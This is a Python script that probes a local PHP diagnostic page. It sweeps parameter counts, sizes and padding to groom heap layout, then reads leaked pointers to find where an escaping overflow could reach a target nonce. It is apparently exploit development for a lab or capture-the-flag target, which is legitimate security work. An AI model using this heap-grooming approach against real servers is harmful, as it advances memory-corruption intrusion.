#!/usr/bin/env python3
import urllib.request, urllib.parse, itertools, re, sys, time
BASE='http://127.0.0.1:18080/diag2.php'

def fetch(params):
    qs=urllib.parse.urlencode(params, doseq=True)
    try:
        with urllib.request.urlopen(BASE+'?'+qs, timeout=3) as r:
            txt=r.read().decode('latin1')
    except Exception as e:
        return None
    vals={}
    for line in txt.splitlines():
        parts=line.split()
        if len(parts)==3:
            vals[parts[0]]=(int(parts[1]), int(parts[2],16))
    return vals

def trial(A,M,extras):
    params=[('A',str(A)),('M',str(M)),('carry','C'*54)] + extras
    return fetch(params)

# warm worker
for _ in range(5): fetch([('A','64'),('M','64'),('carry','C'*54)])
As=[0,1,2,3,4,5,6,7,8,12,16,20,24,28,32,36,40,48,56,64,72,80,88,96,104,112,120,128,144,160,192,224,248,256,280,300,320,384,512,520]
Ms=[0,1,8,16,24,32,40,48,56,64,72,80,96,112,128,160,192,224,248,255,256,280,300,320,384,512,1200]
patterns=[]
# no extras
patterns.append(('none', []))
# one/many query params with varied sizes. actual query values allocated before script.
for n in [1,2,3,4,8,12,16,24,32,48,64,96,128]:
  for sz in [0,1,2,4,8,16,24,31,32,33,39,40,41,48,56,64,80,96,112,128,160,192,224,248,255,256,280,320,384,512,768,1024]:
    extras=[(f'g{i}', chr(65+i%26)*sz) for i in range(n)]
    patterns.append((f'n{n}s{sz}', extras))
# special: last param tail/script prefix lengths around 39
for pad in range(0,80):
    extras=[('g','Q'*pad+'TAIL')]
    patterns.append((f'pad{pad}', extras))

best=[]; count=0
for A in As:
  for M in Ms:
    for pname,extras in patterns:
      vals=trial(A,M,extras)
      count += 1
      if not vals: continue
      nonce=vals['nonce'][1]; fn=vals['fn'][1]; fm=vals['fm'][1]; fr=vals['fr'][1]
      # vulnerable output writes from fn up to escaped len; max approx 6*A, but payload can be mostly apostrophes.
      for label,src in [('fn',fn),('fm',fm),('fr',fr)]:
        dist=nonce-src
        if 0 < dist < 10000:
          rec=(dist,A,M,pname,label,fn,fm,fr,nonce)
          best.append(rec)
          if label=='fn' and dist < 6*A+200:
            print('REACH',rec); sys.stdout.flush()
            raise SystemExit
          if label=='fn' and dist < 2000:
            print('FNPOS',rec); sys.stdout.flush()
      if count%5000==0:
        sb=sorted(best)[:5]
        print('count',count,'best',[(x[0],x[1],x[2],x[3],x[4]) for x in sb]); sys.stdout.flush()
print('DONE',count,'hits',len(best))
for rec in sorted(best)[:50]: print(rec[:5], 'fn',hex(rec[5]),'fm',hex(rec[6]),'fr',hex(rec[7]),'nonce',hex(rec[8]))
